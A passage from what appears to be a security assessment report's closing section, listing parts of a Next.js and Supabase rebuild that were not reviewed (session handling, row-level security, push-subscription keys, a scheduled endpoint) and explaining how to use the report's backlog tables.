**What was not assessed at all: the rebuild itself.** The Next.js + Supabase surface is entirely new and outside this scope — the OAuth callback and session handling, the row-level security policies (the single control standing between one user's tasks and another's, which must be tested by asserting that cross-user reads return zero rows, not by reading the policy text), the push-subscription store (endpoint URLs and keys that let anyone holding them send notifications to a user's device), and the cron or scheduled endpoint that delivers reminders (a publicly reachable trigger unless it is authenticated). **None of those four were reviewed here. They need their own pass, and it should happen before the rebuild carries real data.**

**How to use this document.** The CARRIES table in §3.1 is the rebuild backlog — work it, and re-verify each item against the ported logic rather than assuming the migration fixed it. The OBVIATED table in §3.3 is the list to stop thinking about, with two caveats flagged inline (DT-01's clock hook and DT-50's offline mirror). The NEW-RISK table in §3.2 is work that does not exist yet and will not appear in any diff of the old code. When the rebuild lands, re-run the assessment rather than updating this one — and make the exploit-validation stage actually execute, so that the next report's "CONFIRMED" means more than this one's does.
